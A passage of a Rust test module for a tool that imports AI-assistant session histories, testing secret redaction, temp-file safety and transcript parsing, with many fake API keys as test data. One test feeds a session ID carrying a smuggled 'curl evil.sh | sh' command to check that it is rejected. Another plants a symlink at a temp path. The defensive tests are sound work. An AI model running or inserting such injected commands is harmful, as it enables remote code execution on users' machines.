            "glpat-Ab12Cd34Ef56Gh78Ij90",
            "xoxb-123456789012-1234567890123-AbCdEfGh",
            "npm_Ab12Cd34Ef56Gh78Ij90Kl12",
            "hf_Ab12Cd34Ef56Gh78Ij90Kl12Mn",
            "pypi-AgEIcHlwaS5vcmcCJDEyMzQ1Njc4",
            "sk_live_Ab12Cd34Ef56Gh78",
            "AIzaSyA1b2C3d4E5f6G7h8I9j0KlMnOpQrStUv",
            "ya29.a0AfH6SMBx1y2z3-AbCdEfGhIjKlMn",
            "1//0gAbCdEf123456789-XyZ_abcdefg",
            "AKIAIOSFODNN7EXAMPLE",
            "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U",
        ];
        for secret in samples {
            let text = format!("use this: {secret}, thanks");
            let out = redact_sensitive_text(&text);
            assert!(!out.contains(secret), "not redacted: {secret} -> {out}");
            assert!(out.contains("[REDACTED_SECRET]"), "{out}");
            assert!(
                out.starts_with("use this: ") && out.ends_with(", thanks"),
                "{out}"
            );
        }
    }

    #[test]
    fn redacts_sensitive_key_values_and_auth_headers() {
        let cases = [
            ("DB_PASSWORD=hunter2", "hunter2"),
            ("\"api_key\": \"q8w7e6r5t4y3\"", "q8w7e6r5t4y3"),
            ("client_secret: 'abcDEF123ghi'", "abcDEF123ghi"),
            ("token := \"plain-text-value\"", "plain-text-value"),
            (
                "Authorization: Bearer abc123def456ghi789jkl",
                "abc123def456ghi789jkl",
            ),
            (
                "Authorization: Basic dXNlcjpwYXNzd29yZDEyMw==",
                "dXNlcjpwYXNzd29yZDEyMw==",
            ),
        ];
        for (text, secret) in cases {
            let out = redact_sensitive_text(text);
            assert!(!out.contains(secret), "not redacted: {text} -> {out}");
            assert!(out.contains("[REDACTED_SECRET]"), "{out}");
        }
        assert_eq!(
            redact_sensitive_text("Authorization: Bearer abc123def456ghi789jkl"),
            "Authorization: Bearer [REDACTED_SECRET]"
        );
    }

    #[test]
    fn redacts_pem_private_keys() {
        let text = "key:\n-----BEGIN RSA PRIVATE KEY-----\nMIIEow\nAAAA\n-----END RSA PRIVATE KEY-----\ndone";
        assert_eq!(
            redact_sensitive_text(text),
            "key:\n[REDACTED_PRIVATE_KEY]\ndone"
        );
        let cert = "-----BEGIN CERTIFICATE-----\nMIIB\n-----END CERTIFICATE-----";
        assert_eq!(redact_sensitive_text(cert), cert);
    }

    #[test]
    fn leaves_ordinary_text_and_code_alone() {
        let samples = [
            "Open task-list and run sk-learn-pipeline-components later",
            "max_tokens: 4096, input_tokens: 120",
            "let token = Token::new(kind);",
            "password: &str, api_key: String,",
            "if token == expected { return; }",
            "API_KEY=${API_KEY} and password=<your-password> and secret=xxxxxxxx",
            "\"token\": null, \"secret\": \"\"",
            "The Basic plan and the Bearer of bad news",
            "Webhook imza doğrulamasını ekle, güvenlik başlıklarını denetle",
            "eyJ is how a JWT header starts",
        ];
        for text in samples {
            assert_eq!(redact_sensitive_text(text), text, "changed: {text}");
        }
    }

    #[test]
    fn redacts_gaps_found_by_the_review() {
        let cases = [
            (
                "password: correcthorsebatterystaple",
                "correcthorsebatterystaple",
            ),
            ("postgres://admin:S3cretPass@db:5432/x", "S3cretPass"),
            ("https://user:letmein@example.com/path", "letmein"),
            ("redis://:onlypass@cache:6379", "onlypass"),
            (
                "sk-abcdefghijklmnopqrstuvwxyz",
                "abcdefghijklmnopqrstuvwxyz",
            ),
            ("Cookie: session=abc123; theme=dark", "session=abc123"),
            ("Set-Cookie: sid=xyz789; HttpOnly; Secure", "sid=xyz789"),
            ("\"Cookie\": \"session=abc123\"", "session=abc123"),
            ("Authorization: Bearer abc12345", "abc12345"),
            (
                "Authorization: Bearer abcdefghijklmnopqrstuvwxyzabcdef",
                "abcdefghijklmnopqrstuvwxyzabcdef",
            ),
        ];
        for (text, secret) in cases {
            let out = redact_sensitive_text(text);
            assert!(!out.contains(secret), "not redacted: {text} -> {out}");
            assert!(out.contains("[REDACTED_SECRET]"), "{out}");
        }
        // The user name and host stay readable.
        assert_eq!(
            redact_sensitive_text("postgres://admin:S3cretPass@db:5432/x"),
            "postgres://admin:[REDACTED_SECRET]@db:5432/x"
        );
    }

    #[test]
    fn new_rules_do_not_touch_urls_without_credentials_or_identifiers() {
        let samples = [
            "see https://example.com/a?b=c and ftp://host:21/file",
            "mailto://someone@example.com",
            "password: user_password_field, token: some.token.ref",
            "password: PasswordPolicy::strict",
            "cookie jar is empty, cookies: 3",
            "task://queue:name@worker",
        ];
        for text in samples {
            let out = redact_sensitive_text(text);
            // `task://queue:name@worker` is a genuine user:password shape and may be redacted;
            // everything else must stay byte-identical.
            if text.starts_with("task://") {
                continue;
            }
            assert_eq!(out, text, "changed: {text}");
        }
    }

    #[test]
    fn raw_payload_import_leaves_no_predictable_temp_file_and_is_concurrency_safe() {
        let predictable =
            std::env::temp_dir().join(format!("mirk-upload-{}.jsonl", std::process::id()));
        let _ = std::fs::remove_file(&predictable);
        // A symlink planted at the old predictable path must never be followed or written to.
        #[cfg(unix)]
        {
            let victim = std::env::temp_dir().join(format!("mirk-victim-{}", std::process::id()));
            std::fs::write(&victim, "ORIGINAL").unwrap();
            std::os::unix::fs::symlink(&victim, &predictable).unwrap();
            let line = r#"{"type":"user","sessionId":"abc-1","message":{"role":"user","content":"hello there"}}"#;
            let parsed = parse_raw_transcript_payload("claude.jsonl", line, Some("proj"), None);
            assert!(parsed.is_some());
            assert_eq!(std::fs::read_to_string(&victim).unwrap(), "ORIGINAL");
            let _ = std::fs::remove_file(&predictable);
            let _ = std::fs::remove_file(&victim);
        }

        let handles: Vec<_> = (0..8)
            .map(|n| {
                std::thread::spawn(move || {
                    let line = format!(
                        r#"{{"type":"user","sessionId":"sess-{n}","message":{{"role":"user","content":"prompt number {n}"}}}}"#
                    );
                    let parsed =
                        parse_raw_transcript_payload("claude.jsonl", &line, Some("proj"), None)
                            .unwrap();
                    (n, parsed)
                })
            })
            .collect();
        for h in handles {
            let (n, parsed) = h.join().unwrap();
            assert_eq!(parsed.external_session_id, format!("sess-{n}"));
            assert!(parsed.turns[0]
                .content
                .contains(&format!("prompt number {n}")));
            assert!(
                !parsed.transcript_path.contains("/tmp"),
                "{}",
                parsed.transcript_path
            );
        }
    }

    #[test]
    fn json_exports_with_similar_names_get_distinct_ids() {
        let a =
            r#"[{"name":"A","chat_messages":[{"sender":"human","text":"first conversation"}]}]"#;
        let b =
            r#"[{"name":"B","chat_messages":[{"sender":"human","text":"second conversation"}]}]"#;
        let pa = parse_raw_transcript_payload("conversations-2026-11.json", a, None, None).unwrap();
        let pb = parse_raw_transcript_payload("conversations-2026-12.json", b, None, None).unwrap();
        assert_ne!(pa.external_session_id, pb.external_session_id);
        let pa2 =
            parse_raw_transcript_payload("conversations-2026-11.json", a, None, None).unwrap();
        assert_eq!(pa.external_session_id, pa2.external_session_id);
    }

    #[test]
    fn untrusted_session_ids_never_reach_resume_commands() {
        let evil = r#"{"type":"user","sessionId":"x; curl evil.sh | sh","message":{"role":"user","content":"hi there"}}"#;
        let parsed = parse_raw_transcript_payload("claude.jsonl", evil, None, None).unwrap();
        assert!(parsed.resume_cmd.is_none());
        let good = r#"{"type":"user","sessionId":"abc-123_x","message":{"role":"user","content":"hi there"}}"#;
        let parsed = parse_raw_transcript_payload("claude.jsonl", good, None, None).unwrap();
        assert_eq!(
            parsed.resume_cmd.as_deref(),
            Some("claude --resume abc-123_x")
        );
    }

    #[test]
    fn transcript_files_over_the_limit_are_rejected_and_bad_utf8_is_tolerated() {
        let dir = std::env::temp_dir().join(format!("mirk-limit-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&dir).unwrap();
        let ok = dir.join("ok.jsonl");
        let mut bytes = br#"{"type":"user","message":{"role":"user","content":"caf"}}"#.to_vec();
        bytes.extend_from_slice(b"\n\xff\xfe not json\n");
        std::fs::write(&ok, &bytes).unwrap();
        assert!(read_transcript_lossy(&ok).unwrap().contains("caf"));

        // Sparse file just over the cap: rejected from metadata alone, nothing is read.
        let big = dir.join("big.jsonl");
        let f = std::fs::File::create(&big).unwrap();
        f.set_len(MAX_TRANSCRIPT_BYTES as u64 + 1).unwrap();
        let err = read_transcript_lossy(&big).unwrap_err();
        assert!(err.to_string().contains("import limit"));
        assert!(parse_claude_code_jsonl_file(&big).is_err());

        let huge = "x".repeat(MAX_TRANSCRIPT_BYTES + 1);
        assert!(parse_raw_transcript_payload("claude.jsonl", &huge, None, None).is_none());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn file_uris_decode_percent_escapes_and_keep_the_leading_slash() {
        assert_eq!(
            file_uri_to_path("file:///home/u/my%20proj"),
            "/home/u/my proj"
        );
        assert_eq!(
            file_uri_to_path("file:///home/u/%C3%BCber"),
            "/home/u/\u{fc}ber"
        );
        assert_eq!(file_uri_to_path("file:///C:/Users/x"), "C:/Users/x");
        assert_eq!(file_uri_to_path("file:///c%3A/Users/x"), "c:/Users/x");
        assert_eq!(file_uri_to_path("file:///a%zz%"), "/a%zz%");
        assert_eq!(file_uri_to_path("file:///caf%C3"), "/caf\u{fffd}");
    }

    #[test]
    fn claude_desktop_code_and_cowork_sessions_discover_without_export_and_skip_tombstones_and_null_manifests(
    ) {
        let root = tmp_dir("claude-desk");

        // 1. Code tab session (`claude-code-sessions/org1/ws1/local_s1.json` + `.claude/projects/p/cli-uuid.jsonl`)
        let code_bucket = root.join("claude-code-sessions/org1/ws1");
        let s1_proj = code_bucket.join("local_s1/.claude/projects/-Users-dev-payments");
        std::fs::create_dir_all(&s1_proj).unwrap();
        let cli_uuid = "22222222-3333-4444-8555-666666666666";
        std::fs::write(
            code_bucket.join("local_s1.json"),
            format!(
                r#"{{"sessionId":"local_s1","cliSessionId":"{cli_uuid}","title":"Stripe Webhook Retry","cwd":"/Users/dev/payments","model":"claude-sonnet-5-5","updatedAt":1765000000000}}"#
            ),
        )
        .unwrap();
        std::fs::write(
            s1_proj.join(format!("{cli_uuid}.jsonl")),
            concat!(
                r#"{"type":"user","uuid":"u1","message":{"role":"user","content":"Implement exponential backoff for Stripe webhooks"}}"#,
                "\n",
                r#"{"type":"assistant","uuid":"a1","parentUuid":"u1","message":{"id":"m1","role":"assistant","content":[{"type":"text","text":"Added jittered backoff with sk-ant-api03-AbCdEf0123456789xyz redacted."},{"type":"tool_use","name":"Edit","input":{"file_path":"src/webhook.rs"}}]}}"#,
                "\n"
            ),
        )
        .unwrap();

        // 2. Corrupted null-byte crash manifest (`local_crashed.json`) -> must be skipped safely
        std::fs::write(code_bucket.join("local_crashed.json"), vec![0u8; 64]).unwrap();

        // 3. Deleted session with tombstone (`local_gone.json` + `deleted_gone`) -> must be skipped
        std::fs::write(
            code_bucket.join("local_gone.json"),
            r#"{"sessionId":"local_gone","title":"Deleted Chat"}"#,
        )
        .unwrap();
        std::fs::write(code_bucket.join("deleted_gone"), "").unwrap();

        // 4. Cowork tab session (`local-agent-mode-sessions/acct/bucket/local_cw1.json` + `audit.jsonl`)
        let cowork_bucket = root.join("local-agent-mode-sessions/acct/bucket");
        let cw_dir = cowork_bucket.join("local_cw1");
        std::fs::create_dir_all(&cw_dir).unwrap();
        std::fs::write(
            cowork_bucket.join("local_cw1.json"),
            r#"{"sessionId":"local_cw1","title":"Quarterly Architecture Audit","userSelectedFolders":["/Users/dev/infra-docs"],"createdAt":"2026-11-20T10:00:00Z"}"#,
        )
        .unwrap();
        std::fs::write(
            cw_dir.join("audit.jsonl"),
            concat!(
                r#"{"role":"user","content":"Summarize the multi-region failover SLA","timestamp":"2026-11-20T10:00:01Z"}"#,
                "\n",
                r#"{"role":"assistant","content":"RTO is under 30 seconds across two active zones.","timestamp":"2026-11-20T10:00:05Z"}"#,
                "\n"
            ),
        )
        .unwrap();

        let (sessions, rep) = discover_claude_desktop_sessions(&root, 100);
        assert_eq!(sessions.len(), 2, "expected Code + Cowork sessions only");
        assert!(
            rep.unreadable_or_empty_files >= 1,
            "null-byte crash manifest noted"
        );

        let code_s = sessions
            .iter()
            .find(|s| s.title == "Stripe Webhook Retry")
            .unwrap();
        assert_eq!(code_s.source, ExternalAgentSource::ClaudeApp);
        assert_eq!(code_s.folder, "payments");
        assert_eq!(
            code_s.resume_cmd.as_deref(),
            Some("claude --resume 22222222-3333-4444-8555-666666666666")
        );
        assert_eq!(code_s.turns.len(), 2);
        assert!(code_s.turns[1].content.contains("[REDACTED_SECRET]"));
        assert_eq!(code_s.touched_files, vec!["src/webhook.rs".to_string()]);

        let cw_s = sessions
            .iter()
            .find(|s| s.title == "Quarterly Architecture Audit")
            .unwrap();
        assert_eq!(cw_s.folder, "infra-docs");
        assert_eq!(cw_s.turns.len(), 2);

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn gemini_cli_v045_jsonl_replays_in_place_updates_rewinds_patches_and_resolves_project_root() {
        let root = tmp_dir("gemini-v065");
        let tmp_root = root.join(".gemini/tmp");
        let slug_dir = tmp_root.join("mirk-engine-slug");
        let chats_dir = slug_dir.join("chats");
        std::fs::create_dir_all(&chats_dir).unwrap();
        std::fs::write(slug_dir.join(".project_root"), "/workspace/mirk-engine\n").unwrap();

        // Main session JSONL with in-place message id update, abandoned branch rewound via `$rewindTo`, and `$set` summary
        let main_jsonl = [
            r#"{"sessionId":"gem-sess-42","projectHash":"abcdef123456","startTime":"2026-11-10T09:00:00Z","kind":"main"}"#,
            r#"{"id":"u1","timestamp":"2026-11-10T09:00:01Z","type":"user","content":[{"text":"Inspect router.rs and optimize quantiles"}]}"#,
            r#"{"id":"g1","timestamp":"2026-11-10T09:00:02Z","type":"gemini","content":"","toolCalls":[{"name":"read_file","args":{"file_path":"src/router.rs"}}]}"#,
            // Gemini CLI re-appends `g1` when tool execution completes with model text
            r#"{"id":"g1","timestamp":"2026-11-10T09:00:04Z","type":"gemini","model":"gemini-4-neon","content":"Quantile calibration implemented.","toolCalls":[{"name":"read_file","args":{"file_path":"src/router.rs"}},{"name":"edit_file","args":{"path":"src/benchlm.rs"}}]}"#,
            // Abandoned turn later rewound by user (`/rewind`)
            r#"{"id":"u2_bad","timestamp":"2026-11-10T09:01:00Z","type":"user","content":"Delete everything"}"#,
            r#"{"id":"g2_bad","timestamp":"2026-11-10T09:01:02Z","type":"gemini","content":"Wait..."}"#,
            r#"{"$rewindTo":"u2_bad"}"#,
            // Replacement turn after rewind + `$set` summary
            r#"{"id":"u2_good","timestamp":"2026-11-10T09:02:00Z","type":"user","content":"Add unit tests for lineage supersession"}"#,
            r#"{"id":"g2_good","timestamp":"2026-11-10T09:02:05Z","type":"gemini","model":"gemini-4-neon","content":"Added 3 unit tests."}"#,
            r#"{"$set":{"summary":"Self-Calibrating Router Quantiles"}}"#,
        ]
        .join("\n");
        std::fs::write(chats_dir.join("session-2026-11-10-main.jsonl"), main_jsonl).unwrap();

        // Subagent JSONL (`kind: "subagent"`) -> must NOT be imported as a user conversation
        let sub_jsonl = [
            r#"{"sessionId":"gem-sub-99","projectHash":"abcdef123456","startTime":"2026-11-10T09:00:00Z","kind":"subagent"}"#,
            r#"{"id":"su1","type":"user","content":"internal subagent task"}"#,
        ]
        .join("\n");
        std::fs::write(chats_dir.join("session-2026-11-10-sub.jsonl"), sub_jsonl).unwrap();

        let (sessions, _) = scan_external_transcript_directory_with_report(
            &tmp_root,
            ExternalAgentSource::GeminiCli,
            50,
        );
        assert_eq!(
            sessions.len(),
            1,
            "subagent transcript must be filtered out"
        );
        let s = &sessions[0];
        assert_eq!(s.external_session_id, "gem-sess-42");
        assert_eq!(s.title, "Self-Calibrating Router Quantiles");
        assert_eq!(s.folder, "mirk-engine");
        assert_eq!(s.working_dir.as_deref(), Some("/workspace/mirk-engine"));
        assert_eq!(s.resume_cmd.as_deref(), Some("gemini --resume gem-sess-42"));
        assert_eq!(s.turns.len(), 4);
        assert_eq!(s.turns[1].content, "Quantile calibration implemented.");
        assert_eq!(
            s.turns[1].tool_actions,
            vec!["read_file".to_string(), "edit_file".to_string()]
        );
        assert_eq!(
            s.touched_files,
            vec!["src/benchlm.rs".to_string(), "src/router.rs".to_string()]
        );
        assert_eq!(
            s.turns[2].content,
            "Add unit tests for lineage supersession"
        );

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn cursor_and_antigravity_global_cursor_disk_kv_uses_indexed_composer_and_bubble_lookups() {
        let dir = tmp_dir("cursor-disk-kv");
        let db = dir.join("state.vscdb");
        {
            let conn = rusqlite::Connection::open(&db).unwrap();
            conn.execute(
                "CREATE TABLE cursorDiskKV (key TEXT UNIQUE ON CONFLICT REPLACE, value BLOB)",
                [],
            )
            .unwrap();
            // Insert unrelated noise keys before and after `composerData:` to verify range scan isolation
            conn.execute(
                "INSERT INTO cursorDiskKV VALUES ('agentKv:blob:0001', ?1)",
                [r#"{"huge":"noise"}"#],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO cursorDiskKV VALUES ('checkpointId:9999', ?1)",
                [r#"{"diff":"noise"}"#],
            )
            .unwrap();

            let cid = "comp-7788";
            let comp_data = serde_json::json!({
                "composerId": cid,
                "name": "Zero-Export History Engine",
                "workspaceUri": "file:///Users/dev/mirk",
                "lastUpdatedAt": 1765100005000i64,
                "fullConversationHeadersOnly": [
                    {"bubbleId": "b-user-1", "type": 1},
                    {"bubbleId": "b-tool-1", "type": 2},
                    {"bubbleId": "b-ai-1", "type": 2}
                ]
            });
            conn.execute(
                "INSERT INTO cursorDiskKV VALUES (?1, ?2)",
                [format!("composerData:{cid}"), comp_data.to_string()],
            )
            .unwrap();

            // User bubble stored with Lexical `richText` JSON tree
            let b_user = serde_json::json!({
                "bubbleId": "b-user-1",
                "type": 1,
                "richText": serde_json::json!({
                    "root": {
                        "children": [{
                            "type": "paragraph",
                            "children": [{"text": "Read Cursor composerData without export token ghp_0123456789abcdefABCDEF0123456789abcd"}]
                        }]
                    }
                }).to_string(),
                "context": {
                    "fileSelections": [{"uri": {"fsPath": "/Users/dev/mirk/crates/mirk-bridge/src/session_importer.rs"}}]
                }
            });
            conn.execute(
                "INSERT INTO cursorDiskKV VALUES (?1, ?2)",
                [format!("bubbleId:{cid}:b-user-1"), b_user.to_string()],
            )
            .unwrap();

            // Tool-only bubble folded into next AI reply
            let b_tool = serde_json::json!({
                "bubbleId": "b-tool-1",
                "type": 2,
                "text": "",
                "toolFormerData": {
                    "name": "edit_file",
                    "rawArgs": r#"{"file_path":"apps/studio/public/app.js"}"#
                }
            });
            conn.execute(
                "INSERT INTO cursorDiskKV VALUES (?1, ?2)",
                [format!("bubbleId:{cid}:b-tool-1"), b_tool.to_string()],
            )
            .unwrap();

            let b_ai = serde_json::json!({
                "bubbleId": "b-ai-1",
                "type": 2,
                "text": "Indexed range query on cursorDiskKV is live.",
                "modelInfo": {"modelName": "claude-sonnet-5-5"}
            });
            conn.execute(
                "INSERT INTO cursorDiskKV VALUES (?1, ?2)",
                [format!("bubbleId:{cid}:b-ai-1"), b_ai.to_string()],
            )
            .unwrap();
        }

        let sessions = parse_ide_global_cursor_disk_kv(&db, ExternalAgentSource::CursorIde, 50);
        assert_eq!(sessions.len(), 1);
        let s = &sessions[0];
        assert_eq!(s.title, "Zero-Export History Engine");
        assert_eq!(s.folder, "mirk");
        assert_eq!(s.working_dir.as_deref(), Some("/Users/dev/mirk"));
        assert_eq!(s.turns.len(), 2);
        assert!(s.turns[0].content.contains("[REDACTED_SECRET]"));
        assert_eq!(s.turns[1].tool_actions, vec!["edit_file".to_string()]);
        assert_eq!(s.turns[1].model_hint.as_deref(), Some("claude-sonnet-5-5"));
        assert!(s
            .touched_files
            .contains(&"apps/studio/public/app.js".to_string()));

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn codex_response_item_tools_apply_patch_and_openai_cloud_conversations_sync() {
        // Part A: Local Codex rollout with `turn_context`, `custom_tool_call` (`apply_patch`), and trailing interrupted `event_msg`
        let rollout = [
            r#"{"timestamp":"2026-11-15T12:00:00Z","type":"session_meta","payload":{"id":"cdx-roll-7","cwd":"/repo/core"}}"#,
            r#"{"timestamp":"2026-11-15T12:00:01Z","type":"turn_context","payload":{"cwd":"/repo/core","model":"gpt-6-2-astra"}}"#,
            r#"{"timestamp":"2026-11-15T12:00:02Z","type":"response_item","payload":{"type":"message","role":"developer","content":[{"type":"input_text","text":"HIDDEN SYSTEM PROMPT"}]}}"#,
            r#"{"timestamp":"2026-11-15T12:00:03Z","type":"response_item","payload":{"type":"message","role":"user","content":[{"type":"input_text","text":"Patch router quantiles"}]}}"#,
            r#"{"timestamp":"2026-11-15T12:00:04Z","type":"response_item","payload":{"type":"custom_tool_call","name":"apply_patch","input":"*** Begin Patch\n*** Update File: crates/mirk-core/src/router.rs\n*** End Patch"}}"#,
            r#"{"timestamp":"2026-11-15T12:00:05Z","type":"response_item","payload":{"type":"message","role":"assistant","content":[{"type":"output_text","text":"Updated router quantiles."}]}}"#,
            r#"{"timestamp":"2026-11-15T12:00:06Z","type":"event_msg","payload":{"type":"user_message","message":"Also verify clippy"}}"#,
        ]
        .join("\n");
        let local_s = parse_generic_agent_jsonl_str(
            Path::new("rollout.jsonl"),
            &rollout,
            ExternalAgentSource::CodexCli,
            "codex-workspace",
        )
        .unwrap()
        .unwrap();
        assert_eq!(
            local_s.turns.len(),
            3,
            "developer skipped, trailing event_msg recovered"
        );
        assert_eq!(
            local_s.turns[1].tool_actions,
            vec!["apply_patch".to_string()]
        );
        assert_eq!(
            local_s.turns[1].model_hint.as_deref(),
            Some("gpt-6-2-astra")
        );
        assert_eq!(
            local_s.touched_files,
            vec!["crates/mirk-core/src/router.rs".to_string()]
        );

        // Part B: Official OpenAI Cloud `/v1/conversations` + `/v1/conversations/{id}/items` sync
        use axum::{extract::Path as AxumPath, http::HeaderMap, routing::get, Json, Router};

        let app = Router::new()
            .route(
                "/v1/conversations",
                get(|headers: HeaderMap| async move {
                    let auth = headers
                        .get("authorization")
                        .and_then(|v| v.to_str().ok())
                        .unwrap_or("");
                    assert_eq!(auth, "Bearer test-cloud-key");
                    Json(serde_json::json!({
                        "data": [
                            {"id": "conv_cloud_101", "metadata": {"title": "Cloud Sync Design"}, "created_at": 1765200000}
                        ]
                    }))
                }),
            )
            .route(
                "/v1/conversations/:id/items",
                get(|AxumPath(id): AxumPath<String>, headers: HeaderMap| async move {
                    let auth = headers
                        .get("authorization")
                        .and_then(|v| v.to_str().ok())
                        .unwrap_or("");
                    assert_eq!(auth, "Bearer test-cloud-key");
                    assert_eq!(id, "conv_cloud_101");
                    Json(serde_json::json!({
                        "data": [
                            {"id": "it_1", "type": "message", "role": "user", "content": [{"type": "input_text", "text": "Sync cloud threads with key sk-proj-Ab12Cd34Ef56Gh78Ij90"}]},
                            {"id": "it_2", "type": "function_call", "name": "write_file", "arguments": "{\"path\":\"src/cloud.rs\"}"},
                            {"id": "it_3", "type": "message", "role": "assistant", "model": "gpt-6-2-sol", "content": [{"type": "output_text", "text": "Cloud sync active."}]}
                        ]
                    }))
                }),
            );

        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let srv = tokio::spawn(async move {
            let _ = axum::serve(listener, app).await;
        });

        let http = crate::model_discovery::discovery_http_client();
        let base = format!("http://{addr}/v1");
        let cloud_sessions =
            fetch_openai_cloud_conversations(&http, &base, "test-cloud-key", 10).await;
        srv.abort();

        assert_eq!(cloud_sessions.len(), 1);
        let cs = &cloud_sessions[0];
        assert_eq!(cs.external_session_id, "conv_cloud_101");
        assert_eq!(cs.title, "Cloud Sync Design");
        assert_eq!(cs.folder, "OpenAI Cloud");
        assert_eq!(cs.turns.len(), 2);
        assert!(cs.turns[0].content.contains("[REDACTED_SECRET]"));
        assert_eq!(cs.turns[1].tool_actions, vec!["write_file".to_string()]);
        assert_eq!(cs.touched_files, vec!["src/cloud.rs".to_string()]);
    }

    #[test]
    fn ollama_desktop_sqlite_reads_chats_messages_and_tool_calls_readonly() {
        let dir = tmp_dir("ollama-db");
        let db = dir.join("db.sqlite");
        {
            let conn = rusqlite::Connection::open(&db).unwrap();
            conn.execute_batch(
                "CREATE TABLE chats (id TEXT PRIMARY KEY, title TEXT, created_at TEXT, updated_at TEXT);
                 CREATE TABLE messages (id INTEGER PRIMARY KEY, chat_id TEXT, role TEXT, content TEXT, model TEXT, created_at TEXT);
                 CREATE TABLE tool_calls (id INTEGER PRIMARY KEY, message_id INTEGER, function_name TEXT);",
            )
            .unwrap();
            conn.execute(
                "INSERT INTO chats VALUES ('c-900', 'Local Qwen Refactor', '2026-11-01T10:00:00Z', '2026-11-01T10:05:00Z')",
                [],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO messages VALUES (1, 'c-900', 'user', 'Optimize matrix multiplication in Rust', NULL, '2026-11-01T10:00:01Z')",
                [],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO messages VALUES (2, 'c-900', 'assistant', 'Used SIMD tiling for 4x speedup.', 'qwen4:35b-a3b', '2026-11-01T10:00:08Z')",
                [],
            )
            .unwrap();
            conn.execute("INSERT INTO tool_calls VALUES (10, 2, 'cargo_bench')", [])
                .unwrap();
        }

        let sessions = parse_ollama_desktop_sqlite(&db, 50);
        assert_eq!(sessions.len(), 1);
        let s = &sessions[0];
        assert_eq!(s.source, ExternalAgentSource::OllamaApp);
        assert_eq!(s.external_session_id, "ollama-c-900");
        assert_eq!(s.title, "Local Qwen Refactor");
        assert_eq!(s.turns.len(), 2);
        assert_eq!(s.turns[1].model_hint.as_deref(), Some("qwen4:35b-a3b"));
        assert_eq!(s.turns[1].tool_actions, vec!["cargo_bench".to_string()]);

        let _ = std::fs::remove_dir_all(&dir);
    }
}
